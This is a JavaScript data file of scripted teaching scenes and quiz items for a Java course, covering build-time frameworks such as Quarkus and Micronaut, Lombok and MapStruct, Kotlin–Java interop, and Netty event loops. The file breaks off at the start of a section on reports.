import { sc, qa, lesson } from './sc.js';

const fw = [
  sc(`a server: runs for months /v || b container: comes and goes /h
      s start 5 s~500 /b
      m memory 300 MB~420 /b
      q ten of them; one for each peak /h || n Quarkus; Micronaut; Helidon /g`, [
    ['It used to start once a year.', '-s,m,q,n,b, ^a'],
    ['Then came containers.', '+b'],
    ['Five seconds each time.', '+s'],
    ['300 megabytes for doing nothing.', '+m'],
    ['Times ten.', '+q, q:b'],
    ['So others asked: must that be?', '+n, s=start 1 s:g, s*140, m=memory 90 MB:g, m*220'],
  ]),
  sc(`a look through all classes~200 /b || b read annotations~150 /b || c conditions~130 /h || d proxies~100 /h || e make beans~140 /g || f your first request /g
      x the same answer at every start /h`, [
    ['What does Spring do in five seconds?', '-b,c,d,e,f,x, ^a'],
    ['Look and read.', '+b'],
    ['Is H2 there? Is there already a bean?', '+c'],
    ['Wrap up, make.', '+d, +e'],
    ['Only now: you.', '+f'],
    ['And tomorrow exactly the same again. Why not calculate it BEFORE?', '+x, L0'],
  ], 'getDeclaredConstructors() …   vs   new OrderService(new Repo())'),
  sc(`j OrderService.java /v || c javac + annotation processor /h || o OrderService.class /g || d $OrderService$Definition.class /g || r start: only call /g || x no reflection /g`, [
    ['You write a class.', '-o,d,r,x, ^j'],
    ['The compiler makes one of it.', 'j>c, c>>o'],
    ['And a second one: how to put it together.', 'c>>d, L0'],
    ['When starting: nothing to search. Call.', '+r, d>r'],
    ['A bean is missing? The BUILD says so.', '+x'],
    ['The work has moved from the start to the compiler.', '^c'],
  ], '@Controller("/orders") class … { @Get("/{id}") Order get(long id) }'),
  sc(`a compile /v || b augment: config; CDI; JPA; routes /h || c app /g || r run: only what is left /g || e extension: knows its library /v`, [
    ['Your classes.', '-c,r,e, ^a'],
    ['Then a second step, still in the build.', 'a>b'],
    ['Each library brings somebody who knows what can be done early.', '+e, e>b'],
    ['The result is written down as bytecode.', 'b>>c'],
    ['When starting almost nothing is left.', 'c>>r'],
    ['With the names of Jakarta, not of Spring.', '^a, L0'],
  ], '@Path("/orders") class … { @Inject OrderService s; @GET @Path("/{id}") … }'),
  sc(`s save /v || q quarkus dev /g || b browser: reload /v || n new: under 1 s /g || d PostgreSQL in a container: by itself /h || t tests run along /g`, [
    ['Change something. Save.', '-n,d,t, s>q'],
    ['Reload the page.', 'b>q'],
    ['There it is. Nobody restarted anything.', 'q>>n'],
    ['No database set up? It starts one.', '+d, q>d'],
    ['And the matching tests run along.', '+t, L0'],
  ], 'quarkus dev'),
  sc(`r routing /v || w web server /g || v1 virtual thread /g || v2 virtual thread /g || v3 virtual thread /g || m Helidon MP: with MicroProfile /h || o it used to be Netty: do not block /d`, [
    ['You say which way goes where. In code.', '-v1,v2,v3,m, r>w, L0'],
    ['Before: a few threads, and never wait.', '^o'],
    ['Now each request gets a virtual thread.', 'o:d, +v1, +v2, +v3, w>v1, w>v2, w>v3'],
    ['Waiting is allowed. The code is ordinary.', '^v2'],
    ['Would you rather have annotations? That exists too.', '+m'],
  ], 'WebServer.builder().routing(r -> r.get("/hello", (q, p) -> p.send("hi")))'),
  sc(`m MicroProfile: a standard /g
      a Config /v || b Fault Tolerance /v || c Health /v || d JWT /v || e REST Client /v
      q Quarkus /h || h Helidon /h || o Open Liberty /h || s Spring: own names; same ideas /d`, [
    ['Services need more than Jakarta.', '-q,h,o,s, ^m'],
    ['Settings. Again when it fails. Am I well?', '+a, m>a, m>b, m>c'],
    ['Who is it? Call others.', 'm>d, m>e'],
    ['Several build it.', '+q,h,o, q~a, h~c, o~e'],
    ['Spring has the same with other names.', '+s, L0'],
  ], '@Inject @ConfigProperty(name = "shop.vat") int vat;'),
  sc(`j JVM: start 1–5 s; 150–300 MB /h || n native: 0.02–0.1 s; 30–80 MB /g
      c everything reachable is compiled /v || r reflection by name: NOT seen /b || f reflect-config.json /g || b build: minutes /b || p at full load often slower /h`, [
    ['One file. No JVM.', '-c,r,f,b,p, ^j,n'],
    ['Starts before you look.', '^n'],
    ['The price: only what it can SEE goes in.', '+c, n>c'],
    ['A class called by its name in a text?', '+r, r:b'],
    ['Then say it beforehand.', '+f, r>f, L0'],
    ['Building takes long, and there is no JIT that goes on learning.', '+b, +p'],
  ], 'everything must be known at build time'),
  sc(`a Spring Boot 5 s~500 /b
      b with AOT cache~230 /g
      c CRaC: woken up~40 /g
      t training run /h || k app.aot /g || n native~20 /v`, [
    ['The JDK does not sleep either.', '-b,c,t,k,n, ^a'],
    ['Start once for practice.', '+t, L0'],
    ['Loaded classes and experience go into a file.', 't>>k'],
    ['The next start: about half. Without other code.', '+b, k>b, L1'],
    ['Or freeze a running one and thaw it out.', '+c'],
    ['The distance gets smaller.', '+n'],
  ], 'java -XX:AOTCacheOutput=app.aot -jar shop.jar\njava -XX:AOTCache=app.aot -jar shop.jar'),
  sc(`a service with 40 classes: 2 weeks; start 0.9 s /g || b the next one: 600 classes /v
      x1 Spring Batch /b || x2 company library /b || x3 templates /b || x4 knowledge /b || r three months /b`, [
    ['A great success!', '-b,x1,x2,x3,x4,r, ^a'],
    ['On to the next.', '+b, a>b'],
    ['It uses this. And this.', '+x1, +x2, b>x1!, b>x2!'],
    ['And what everybody knows by heart.', '+x3, +x4'],
    ['Three seconds won. Three months lost.', '+r, r:b'],
    ['The code is the smallest part.', '^x1,x2,x3,x4, L0'],
  ], 'cost = code + libraries + templates + knowledge + recruitment'),
  sc(`s Spring Boot /g || q Quarkus /v || m Micronaut /v || h Helidon /v
      s1 largest; most jobs /g || q1 dev mode; native; Kubernetes /v || m1 compiler; small /v || h1 virtual threads; follows the JDK /v
      z who looks after it in 2031? /h`, [
    ['Side by side.', '-s1,q1,m1,h1,z, ^s,q,m,h'],
    ['An answer for every question.', 's>>s1'],
    ['Pleasant for developers.', 'q>>q1'],
    ['Little magic.', 'm>>m1'],
    ['Close to Java.', 'h>>h1'],
    ['This question decides more often than the seconds.', '+z'],
  ]),
  sc(`j Javalin: ten lines /g || d Dropwizard /v || v Vert.x /h || p Play /v || o Java EE server /d
      j1 tools; teaching /g || d1 proven parts; before Boot /v || v1 events /h`, [
    ['What else may you meet?', '-j1,d1,v1, ^j,d,v,p,o'],
    ['A small web service without ceremony.', 'j>>j1, L0'],
    ['Older than Spring Boot, the same idea.', 'd>>d1'],
    ['Not a framework, a toolbox.', 'v>>v1'],
    ['You need not be able to do them. Only place them.', '^j,d,v,p,o'],
  ], 'Javalin.create().get("/", ctx -> ctx.result("hi")).start(8080)'),
  sc(`f 120 small functions /v || s Spring: 4 s cold; 1 GB /b || q Quarkus native: 0.2 s; 256 MB /g || k $bill=100 %
      t first ONE difficult one; two weeks /h || o 14 ordinary services: stay on Spring /g`, [
    ['Functions that start all the time.', '-q,t,o, f>s'],
    ['Here the start is everything.', 's:b, ^k'],
    ['Try with the hardest one. With tests and pipeline.', '+t'],
    ['Then all.', '+q, f>q, s:d, k=33 %:g'],
    ['And the normal ones?', '+o'],
    ['They run for months. There it brings nothing.', '^o'],
  ]),
  qa('What should you be able to say?', [['common idea', 'from start to build', 'All of them.'], ['Micronaut', 'compiler writes the beans', 'No reflection.'], ['Quarkus', 'second build step', 'Extensions.'], ['native', 'only what is visible', 'Quick start.'], ['Spring too', 'AOT; cache', 'Gets closer.']], 'Understand the principle. Then the product is a detail.'),
];

const lombok = [
  sc(`f 10 fields /g || c 120 lines: get; set; equals; hashCode … /b || a @Data /h || w who reads all that? /v || n field 11: forgotten in equals /b`, [
    ['Ten fields.', '-a,n,w, f>c'],
    ['The IDE writes it in seconds.', '^c'],
    ['But you read it for years.', '+w, w>c!'],
    ['And the eleventh gets forgotten.', '+n, n:b'],
    ['Or one line.', '-w,n, +a, c:d, a>f, L0'],
  ], '@Data class Point { int x; int y; }'),
  sc(`s source /v || t syntax tree in the compiler /h || l Lombok /b || c class: with getName() /g || i IDE: needs a plug-in /d || n normal processor: only NEW files /g || d delombok: shows it /g`, [
    ['The compiler builds a tree of your code.', '-c,i,d, s>t'],
    ['Others may only add new files.', '^n'],
    ['Lombok reaches into the tree.', 'l>t!, t:b'],
    ['Methods hang there that nobody wrote.', 't>>c'],
    ['So the IDE must know about it, and a new JDK may break it.', '+i'],
    ['You want to see what it did? One can.', '+d, L0'],
  ], 'javac internals ← Lombok        official API ← MapStruct'),
  sc(`g @Getter /g || r @RequiredArgsConstructor /g || l @Slf4j /g
      g1 getName() /v || r1 OrderService(Repo repo) /v || l1 static final Logger log /v
      n new final field: constructor grows along /g`, [
    ['Three that nobody argues about.', '-g1,r1,l1,n, ^g,r,l'],
    ['Reading.', 'g>>g1'],
    ['Everything that is final goes into the constructor. Just right for Spring.', 'r>>r1, L0'],
    ['A log.', 'l>>l1'],
    ['Another dependency? One line.', '+n, n>r1'],
  ], '@Service @RequiredArgsConstructor class OrderService { private final Repo repo; }'),
  sc(`b0 0|1|2|3|4|5|6|7
      t %Tag;name=old /v || h $hashCode mod 8=3 || q contains(t)? /h || n false! /b`, [
    ['A tag into the HashSet. Place 3.', '-q,n, t>b0, b03=Tag:g'],
    ['@Data gives a setter. So somebody uses it.', 't.name=new:h, L0'],
    ['Its hash is now another one.', 'h=7:b'],
    ['Is it in there?', '+q, q>b0, b07:b'],
    ['Looks at place 7. Nothing.', '+n'],
    ['But it lies at 3. Lost for ever. Too much was allowed.', 'b03:b, L1!'],
  ], 't.setName("new");\nset.contains(t)   // false'),
  sc(`l log.debug(order) /v || o Order.toString() /h || i Item.toString() /h || n $on the stack=1 || x StackOverflowError /b || g only id in it /g`, [
    ['A harmless line.', '-x,g, l>o'],
    ['Writes its items.', 'o>i, n=2'],
    ['Each item writes its order.', 'i>o, n=3'],
    ['That its items. That its order …', 'o>i, i>o, n=5 000:b'],
    ['Down.', '+x, o,i:b'],
    ['Never @Data on entities. Write it yourself: only the id.', '-x, +g, o,i:g, n=1:g, L0'],
  ], '@Entity @Getter class Order { … @Override public String toString() { return "Order " + id; } }'),
  sc(`a .customer("Ana") /v || b .item("Pen") /v || c .item("Book") /v || d .build() /g || o %Order;customer=;items=;priority= /g || x int priority = 3 … is 0! /b`, [
    ['Say what you mean.', '-x, a>o, o.customer=Ana'],
    ['One by one.', 'b>o, o.items=Pen'],
    ['Another.', 'c>o, o.items=Pen; Book'],
    ['Finished. The list can no longer be changed.', 'd>o'],
    ['But the preset 3?', '+x, o.priority=0:b, L0!'],
    ['It is ignored, unless you say so.', 'x:d, o.priority=3:g, L1'],
  ], 'private int priority = 3;\n@Builder.Default private int priority = 3;'),
  sc(`r record /g || d DTO; value; key; event /v || e JPA entity /h || s Spring service /v || m many optional ones /v
      r1 record /g || e1 class; @Getter /h || s1 @RequiredArgsConstructor /g || m1 @Builder /h`, [
    ['The language can do it itself today.', '-r1,e1,s1,m1, ^r, L0'],
    ['Most cases.', 'd>>r1'],
    ['JPA wants empty constructor and change. No record.', 'e>>e1'],
    ['Here it saves the most.', 's>>s1'],
    ['Records have no builder.', 'm>>m1'],
    ['So: record first. Lombok for the rest.', '^r1'],
  ], 'record Point(int x, int y) { }'),
  sc(`a allowed: @Getter @RequiredArgsConstructor @Slf4j @Builder /g
      b not: @SneakyThrows @Cleanup val; @Data on entities /b
      f lombok.config /h || c build stops /g`, [
    ['It can do more than is good for us.', '-f,c, ^b'],
    ['Agree: this yes.', '^a'],
    ['This hides something from the caller.', 'b:b'],
    ['Written in a wiki? Forgotten.', '^b'],
    ['Written into a file that Lombok reads.', '+f, b>f, L0'],
    ['Then the build says it.', 'f>>c'],
  ], 'lombok.sneakyThrows.flagUsage = error'),
  sc(`i interface OrderMapper { toDto } /v || c compiler /h || m %OrderMapperImpl;customer=order.getCustomer();total=order.getTotal() /g || r by reflection: slow; mistakes only when running /d`, [
    ['You only say: this into that.', '-m, ^i, L0'],
    ['Others search while running.', '^r'],
    ['This one writes code. While compiling.', 'i>c, c>>m'],
    ['Quite ordinary lines. One can read them, and stop in them.', '^m'],
    ['As quick as by hand.', 'r:d, m.customer=order.getCustomer():g, m.total=order.getTotal():g'],
  ], '@Mapper interface OrderMapper { OrderDto toDto(Order o); }'),
  sc(`o %Order;customer=→ name: Ana;date=2026-12-24;note=null /v
      m1 source = customer.name /g || m2 dateFormat /g || m3 defaultValue /g || m4 ignore = true /d
      d %OrderDto;customerName=;date=;note=;internal= /g`, [
    ['The names do not fit.', '-m1,m2,m3,m4, ^o,d'],
    ['Go one deeper.', '+m1, o>m1, m1>d, d.customerName=Ana, L0'],
    ['Another form.', '+m2, o>m2, m2>d, d.date=24.12.2026'],
    ['Nothing there? Then this.', '+m3, o>m3, m3>d, d.note=none'],
    ['This one deliberately not.', '+m4, d.internal=–:d'],
    ['Everything with the same name goes by itself.', '^o,d'],
  ], '@Mapping(source = "customer.name", target = "customerName")'),
  sc(`e %Order;shippingDate=26 Dec /v || d %OrderDto;deliveryDate= /h || w warning 187 of 200 /d || c customer: empty field /b || x BUILD FAILURE /b || g one line; one minute /g`, [
    ['A new field. Called differently on the other side.', '-w,c,x,g, ^e,d'],
    ['MapStruct finds nothing, and warns.', '+w, e>d!'],
    ['Nobody reads the 187th warning.', 'w:d'],
    ['The customers notice it.', '+c, d>c!, d.deliveryDate=null:b'],
    ['Make an error of it.', '-w,c, +x, L0'],
    ['Then it costs one minute.', '+g, d.deliveryDate=26 Dec:g, x:d'],
  ], 'unmappedTargetPolicy = ReportingPolicy.ERROR'),
  sc(`p %Patch;note=ring twice;total=null /v || u update(patch; @MappingTarget order) /h || o %Order 7;note=;total=49 /g || j JPA notices: UPDATE /g`, [
    ['Only the note is to change.', '-j, ^p'],
    ['Not make a new one. Write INTO the one there.', 'p>u, u>o'],
    ['null too?', 'o.total=null:b, o.note=ring twice'],
    ['Then the price would be gone.', '^o'],
    ['null means: not sent. Leave it.', 'o.total=49:g, L0'],
    ['And at the end of the transaction JPA saves by itself.', 'o>>j'],
  ], '@BeanMapping(nullValuePropertyMappingStrategy = IGNORE) void update(Patch p, @MappingTarget Order o)'),
  sc(`m MapStruct /h || c %class Order;customer=private;getCustomer()=missing /b || l Lombok /v || x “No property named customer” /b || b lombok-mapstruct-binding /g || o ✓ /g`, [
    ['Both work while compiling.', '-x,b,o, ^m,l'],
    ['MapStruct comes first. Looks: no getter.', 'm>c'],
    ['But there is an annotation right there!', '+x, x:b'],
    ['Lombok had not had its turn yet.', '^l'],
    ['One small library: first Lombok, then MapStruct.', '-x, +b, l>c'],
    ['Now.', 'm>c, +o, c:g, L0'],
  ], 'annotationProcessor: lombok, lombok-mapstruct-binding, mapstruct-processor'),
  qa('What to remember.', [['data', 'record', 'First choice.'], ['service', 'constructor; log', 'Lombok is good at it.'], ['entity', 'never @Data', 'Endless loop.'], ['copying', 'MapStruct', 'Gap = error.'], ['new JDK', 'first update Lombok', 'It reaches inside.']], 'Do not believe, look: javap -p Order.class'),
];

const kotlin = [
  sc(`j Order.java /v || k Price.kt /h || c1 javac /v || c2 kotlinc /h || b .class /g || m the same JVM /g || r one JAR /g`, [
    ['Two languages.', '-b,m,r, ^j,k'],
    ['Two compilers.', 'j>c1, k>c2'],
    ['The same bytecode.', 'c1>>b, c2>b'],
    ['The JVM does not see any difference.', 'b>>m'],
    ['Each can call the other.', 'j>k, k>j'],
    ['Android, and more and more servers.', 'b>>r, L0'],
  ], '.java + .kt → .class → one JAR'),
  sc(`a final var x = 1; /v || a1 val x = 1 /h
      b new Order("7") /v || b1 Order("7") /h
      c a == null ? b : a /v || c1 a ?: b /h
      d a.equals(b) /v || d1 a == b /h
      e x instanceof Card c /v || e1 x is Card /h`, [
    ['You can already read most of it.', '-a1,b1,c1,d1,e1, ^a,b,c,d,e'],
    ['val: never again. var: may change.', 'a>>a1'],
    ['Without new. Without a semicolon.', 'b>>b1'],
    ['If null, then this.', 'c>>c1'],
    ['Careful: == compares the content!', 'd>>d1, d1:b'],
    ['And afterwards x IS a Card.', 'e>>e1'],
  ]),
  sc(`a String /g || b String? /h
      x name.length ✗ /b || y name?.length /g || z ?: 0 /g || c the compiler refuses /b`, [
    ['Never null.', '-x,y,z,c, ^a'],
    ['With a question mark: perhaps null.', '^b'],
    ['Simply use it?', '+x, b>x!'],
    ['Does not even compile.', '+c, x:b'],
    ['Only if there is one.', '-x,c, +y, b>y, L0'],
    ['And otherwise zero.', '+z, y>z'],
  ], 'name?.length ?: 0'),
  sc(`j Java: String getCity() /v || p String! : nobody knows /h || k val city: String /g || n null /b || x NullPointerException. In Kotlin! /b || s @Nullable: then it knows /g`, [
    ['A method from Java.', '-n,x,s, ^j'],
    ['Null possible? The signature does not say.', 'j>p'],
    ['You write: never null. The compiler believes you.', 'p>k, L0'],
    ['Then this comes.', '+n, j>n, n>k!'],
    ['Bang. Right at the border.', '+x, k:b'],
    ['Write it down in the Java code.', '-x,n, +s, s>j, k=val city: String?:g'],
  ], 'val city: String = customer.city'),
  sc(`d data class Order(id total = 0) /h
      a equals; hashCode; toString /g || c copy /g || m component1() /v
      o1 %Order;id=7;total=49 /v || o2 %Order;id=7;total=5 /g || j from Java: getId() /d`, [
    ['One line.', '-a,c,m,o1,o2,j, ^d'],
    ['You know these from the record.', 'd>>a, d>>m'],
    ['And this Java does not have yet.', 'd>>c'],
    ['The same, only the total different.', '+o1, o1>>o2, L0'],
    ['From Java it is called getId, not id.', '+j'],
  ], 'order.copy(total = 5)'),
  sc(`f fun String.shout() /h || c "hi".shout() /g || s static shout(String s) /v || j Java: TextsKt.shout("hi") /v || x changes String? no /b`, [
    ['String gets a new method?', '-s,j,x, ^f'],
    ['Looks like it.', 'f>c, L0'],
    ['String is final. Nobody changes it.', '+x'],
    ['In truth: a static method, the text goes in as the first value.', '-x, f>>s, L1'],
    ['From Java one can see that.', 's>>j'],
    ['So the DECLARED type decides, not the real one.', '^s'],
  ], '"hi".shout()\nstatic String shout(String $this$shout)'),
  sc(`o object Config /h || o1 Config.INSTANCE.zone() /v
      c companion object in Repo /h || c1 Repo.Companion.open() /v
      j @JvmStatic /g || j1 Config.zone() /g`, [
    ['There is no static.', '-o1,c1,j,j1, ^o,c'],
    ['Exactly one of these.', '^o'],
    ['From Java like this.', 'o>>o1'],
    ['What belongs to a class.', 'c>>c1'],
    ['Not pretty.', 'o1,c1:h'],
    ['One word, and Java sees a real static method.', '+j, j>>j1, L0'],
  ], '@JvmStatic, @JvmField, @JvmOverloads, @JvmName, @Throws'),
  sc(`k fun load(): String /h || e throws an IOException /b || j Java calls it /v || w catch (IOException e): does not compile /b || t @Throws(IOException::class) /g || g now it does /g`, [
    ['Kotlin forces nobody to catch anything.', '-e,w,t,g, ^k'],
    ['Something goes wrong in there.', '+e, k>e'],
    ['Java wants to catch it …', 'j>k'],
    ['“That is never thrown here!”', '+w, j>w!'],
    ['Write it on it.', '-w, +t, t>k, L0'],
    ['Then it works.', '+g, j>g'],
  ], '@Throws(IOException::class) fun load(): String'),
  sc(`k class OrderService: final! /b || s Spring: wants to inherit /v || x @Transactional: nothing happens /b
      a kotlin-spring: makes open /g || b kotlin-jpa: empty constructor /g || c @field:NotBlank /h`, [
    ['Classes are closed by default.', '-x,a,b,c, ^k'],
    ['Spring puts a shell round it, by inheriting.', 's>k!'],
    ['Does not work.', '+x'],
    ['A plug-in opens exactly these classes.', '-x, +a, a>k, k=class OrderService: open:g, s>k'],
    ['JPA needs an empty constructor.', '+b'],
    ['And for checks: say that the FIELD is meant.', '+c, L0'],
  ], 'data class NewOrder(@field:NotBlank val customer: String)'),
  sc(`f suspend fun find(id) /h || p pauses: holds no thread /g || s compiler: state machine /v || j Java sees: find(String Continuation) /b || v virtual threads: ordinary code /g`, [
    ['A function that may pause.', '-p,s,j,v, ^f'],
    ['Meanwhile the thread does something else.', '+p, f>p'],
    ['The compiler cuts it into pieces.', '+s, f>s'],
    ['From Java: hard to use.', '+j, s>j!, L0'],
    ['Java solves the same thing underneath, in the JVM.', '+v'],
    ['Both are good. In mixed projects the right one is easier.', '^v'],
  ], 'suspend fun find(id): Order? → Object find(String, Continuation)'),
  sc(`j src/main/java /v || k src/main/kotlin /h || a 1 kotlinc: reads .java too /h || b 2 javac: reads Kotlin’s .class /v || r 3 one JAR /g || x Lombok: Kotlin does not see its getters /b`, [
    ['Both in one project. Each uses the other. Who first?', '-a,b,r,x, ^j,k'],
    ['Kotlin. It can read Java sources.', '+a, k>a, j>a'],
    ['Then Java, with what Kotlin has made.', '+b, a>b, j>b'],
    ['Together.', 'b>>r'],
    ['Lombok writes only in step 2. Kotlin was here before.', '+x, a>x!'],
    ['So change to records first.', 'x:d, L0'],
  ], 'src/main/kotlin + src/main/java'),
  sc(`a data /v || b closed families /v || c many threads /v || d null /v
      a1 record | data class /g || b1 sealed + switch | sealed + when /g || c1 virtual threads | coroutines /g || d1 annotations | in the TYPE /h`, [
    ['2017 the distance was large. And today?', '-a1,b1,c1,d1, ^a,b,c,d'],
    ['Made up for.', 'a>>a1'],
    ['Made up for.', 'b>>b1'],
    ['Solved differently.', 'c>>c1'],
    ['Here Kotlin is still ahead.', 'd>>d1'],
    ['So the question is: who looks after it in five years?', '^d1'],
  ]),
  sc(`t tests /g || n new classes /g || o old ones: when touched /h || r all at once /b
      i IDE converts: !! everywhere /b || c 1 only convert /v || d 2 make beautiful /g`, [
    ['Everything over the weekend?', '-t,n,o,i,c,d, ^r'],
    ['No. First the tests: no danger, everybody learns.', '-r, +t'],
    ['Then new ones.', '+n, t>n'],
    ['Old ones only when somebody has to go in anyway.', '+o, n>o'],
    ['The machine translates, but it looks like Java.', '+i'],
    ['Two commits. Otherwise nobody sees what was changed.', '+c, +d, c>d, L0'],
  ], 'commit 1: rename + convert      commit 2: idiomatic'),
  qa('What does a Java developer need to know?', [['String?', 'perhaps null', 'Check.'], ['String!', 'from Java: unknown', 'Careful.'], ['==', 'compares content', '=== the object.'], ['Spring', 'plug-in for open', 'Otherwise no shell.'], ['from Java', 'Kt; INSTANCE; @Jvm…', 'javap shows it.']], 'When in doubt: look with javap what Java sees.'),
];

const netty = [
  sc(`a WebFlux /v || b gRPC /v || c Lettuce: Redis /v || d Gateway /v || e Quarkus /v
      n Netty /g
      o NIO; epoll /d || s stack trace: io.netty.channel … /h`, [
    ['You do not use Netty?', '-n,o,s, ^a,b,c,d,e'],
    ['Oh yes. All of these do.', '+n, a>n, b>n, c>n, d>n, e>n'],
    ['Below it the operating system.', '+o, n>o'],
    ['One day a stack trace looks like this.', '+s'],
    ['Then it is good to know what is under the bonnet.', '^n'],
  ]),
  sc(`c0 1|2|3|4|…|10 000 || t one thread /g || s select(): who has something? /h || x a thread each: 10 GB of stacks /b`, [
    ['10,000 connections. Nearly all are silent.', '-s,t, ^c0'],
    ['A thread for each? They only wait.', '^x, x:b'],
    ['One that ASKS.', '-x, +t, +s, t>s, L0'],
    ['3 has something. Quickly.', 's>c0, c02:g'],
    ['10,000 too.', 'c02:n, c05:g, t>c0, L1'],
    ['Back again. Only: it must never wait.', 'c05:n, t>s'],
  ], 'selector.select();\nfor (key : ready) handle(key);'),
  sc(`k bytes /d || a LineBasedFrameDecoder /v || b StringDecoder /v || e EchoHandler: yours /g || c StringEncoder /h || o bytes out /d || l EventLoop: always the same thread /g`, [
    ['A connection has a row of helpers.', '-l,o, ^a,b,e,c'],
    ['Bytes come. Cut into lines.', 'k>a'],
    ['Text.', 'a>b'],
    ['Now you.', 'b>e'],
    ['The answer goes back out.', 'e>c, c>>o'],
    ['Always the same thread. So no lock.', '+l, L0'],
  ], 'p.addLast(new LineBasedFrameDecoder(100), new StringDecoder(), …, new EchoHandler())'),
  sc(`s send("hello") send("you") /v
      p1 hel /h || p2 lo⏎you⏎ /h
      b collects until ⏎ /g || r1 hello /g || r2 you /g || x “one send is one read” /b`, [
    ['Two messages.', '-p1,p2,b,r1,r2,x, ^s'],
    ['One thinks: they come like that.', '+x'],
    ['On the way: other pieces.', 's>>p1, x:b'],
    ['The rest, with the next one stuck to it.', '-x, s>>p2'],
    ['TCP only knows bytes. Where does it end? YOU say.', '+b, p1>b, p2>b, L0'],
    ['Collect, cut.', 'b>>r1, b>>r2'],
  ], '"hel" → nothing · "lo\\nyou\\n" → "hello", "you"'),
  sc(`p pool: used again /g || b %ByteBuf;refCnt=1 /v || a handler A /v || c handler B /v || x leak: never given back /b || y used after 0: exception /b`, [
    ['Memory outside the heap. From a pool.', '-c,x,y, p>b'],
    ['One user.', 'b>a, L0'],
    ['Pass it on, and keep it: two.', '+c, b>c, b.refCnt=2:h, L1'],
    ['A is finished.', 'b.refCnt=1:g, a:d, L2'],
    ['B too: zero. Back into the pool.', 'b.refCnt=0:d, c:d, b>p'],
    ['Forgotten: slowly full. Too early: exception.', '+x, +y'],
  ], 'ByteBuf b = alloc.buffer();   // 1\nb.retain();                   // 2\nb.release();                  // whoever is last'),
  sc(`g EventLoopGroup /v || t NioServerSocketChannel /v || i ChannelInitializer /h || s ServerBootstrap /g || p port 9000 /g || c1 connection 1: pipeline /g || c2 connection 2: pipeline /g`, [
    ['Three ingredients.', '-p,c1,c2, ^g,t,i'],
    ['Who works? Which kind? What with each new one?', 'g>s, t>s, i>s, L0'],
    ['Open the door.', 's>>p, L1'],
    ['Somebody comes: a row of its own.', 'p>>c1'],
    ['The next: another one. New handlers!', 'p>>c2'],
    ['And in the end switch off cleanly.', '^g, L2'],
  ], 'new ServerBootstrap().group(g).channel(NioServerSocketChannel.class).childHandler(init)\n.bind(9000).sync()\ngroup.shutdownGracefully()'),
  sc(`r requests /v || e0 1|2|3|4|5|6|7|8 || d <db> JdbcTemplate: 5 ms /b || n $per second=4 000 || g boundedElastic; or a cache /g`, [
    ['A gateway. Eight threads.', '-d,g, r>e0'],
    ['Somebody asks the database. Only 5 ms!', '+d, e00>d, e00:b'],
    ['In the test: nothing noticed.', '^d'],
    ['Under load all eight stand there.', 'e01:b, e02:b, e03:b, e04:b, e05:b, e06:b, e07:b'],
    ['8 × 200. More does not go. For ALL requests.', 'n=1 600:b, L0'],
    ['Waiting belongs somewhere else.', '+g, g>d, e00:g, e01:g, e02:g, e03:g, e04:g, e05:g, e06:g, e07:g, n=4 000:g'],
  ], 'reactor-http-epoll-1 … at JdbcTemplate.query'),
  sc(`y you: 100 MB /v || c mobile phone: slow /h || w $writable=yes
      q waiting in memory~40 /g`, [
    ['write only puts it in a queue.', 'y>q, q>c'],
    ['You are quicker than the phone.', 'y>q, q*220, q:h'],
    ['500 of these: memory full.', 'q*420, q:b'],
    ['There is a mark. Above it: stop.', 'q*200, q:h, w=no:b'],
    ['It drains away.', 'q>c, q*60, q:g'],
    ['Go on.', 'w=yes:g, y>q, L0'],
  ], 'if (channel.isWritable()) write(next) else wait for channelWritabilityChanged'),
  sc(`w Web verticle /v || b event bus /g || p Price verticle /h || u browser /v || o another JVM /d`, [
    ['Small units. Each has its thread.', '-o, ^w,p'],
    ['They do not know each other.', 'u>w'],
    ['“price, please”, onto the bus.', 'w>b, L0'],
    ['Whoever is responsible hears it.', 'b>p'],
    ['Answer.', 'p>b 30, b>w, w>u'],
    ['It may stand in another JVM. Nobody notices.', '+o, b>o'],
  ], 'vertx.eventBus().request("price", json).onSuccess(m -> …)'),
  sc(`u load user /v || o compose: their orders /v || a A: price /h || b B: stock /h || l Future.all /g || r recover: from the cache /h || e answer /g`, [
    ['After that this.', '-r, u>o'],
    ['Two at the same time.', 'o>a, o>b'],
    ['Wait for both.', 'a>l, b>l'],
    ['Answer.', 'l>e'],
    ['One fails?', 'b:b, b>l!'],
    ['Then a substitute.', '+r, b>r, r>l, b:d, L0'],
  ], 'users.load(7).compose(u -> Future.all(price(u), stock(u))).recover(e -> cached(7))'),
  sc(`v virtual threads: ordinary code /g || e event loop: by hand /h
      a REST + database /v || b gateway; proxy /v || c 100 000 WebSockets /v || d own protocol /v`, [
    ['Do we still need that?', '^v,e'],
    ['Virtual threads do it inside: wait, and the thread does something else.', '^v'],
    ['The normal case: this one.', 'a>v, L0'],
    ['Much passing through, hardly any calculating.', 'b>e'],
    ['Very many who say little.', 'c>e'],
    ['Bytes of your own.', 'd>e'],
  ], 'Executors.newVirtualThreadPerTaskExecutor()'),
  sc(`c EmbeddedChannel /g || a h | ello⏎ /v || b he | llo⏎ /v || d hel | lo⏎ /v || r hello ✓ /g || n no network; no port /g`, [
    ['On your own computer everything always comes in one piece.', '-a,b,d,r, ^n'],
    ['So play the network yourself.', '^c'],
    ['Cut here.', '+a, a>c, L0'],
    ['And here.', '+b, b>c'],
    ['At EVERY place.', '+d, d>c'],
    ['Always the same result? Then it is right.', 'c>>r'],
  ], 'new EmbeddedChannel(handlers…).writeInbound(half1); … writeInbound(half2)'),
  sc(`d devices: 20 000 /v || s server /g || n $open=2 000 || x “Too many open files” /b || i IdleStateHandler: 60 s silent → close /g || h heartbeat every 30 s /g`, [
    ['Devices hang on.', '-x,i,h, d>s'],
    ['The mobile network separates them. Tells nobody.', 'd/s, d>s, n=8 000:h'],
    ['They come again. The old ones stay open.', 'n=20 000:b'],
    ['Full.', '+x, s:b'],
    ['Whoever is silent for a minute is put out.', '-x, +i, i>s, s:g, n=2 000:g, L0'],
    ['And whoever is alive says so now and then.', '+h, h>s'],
  ], 'p.addLast(new IdleStateHandler(60, 0, 0));'),
  qa('What to remember.', [['event loop', 'never wait', 'Not even 5 ms.'], ['message', 'where does it end?', 'With a maximum.'], ['ByteBuf', 'the last one gives back', 'Count.'], ['slow ones', 'isWritable', 'Otherwise memory full.'], ['silent', 'close', 'After 60 s.']], 'And first ask: are virtual threads enough?'),
];

const reports = [
  sc(`u “Can I have that as Excel?” /v || e Excel /g || p PDF /h || s Swing from 2009 /d || c the course: all REST /v`, [
    ['Learned everything about REST.', '-u,e,p,s, ^c'],
    ['First week at work.', '+u, u>c'],
    ['Lists as Excel.', '+e, u>e'],
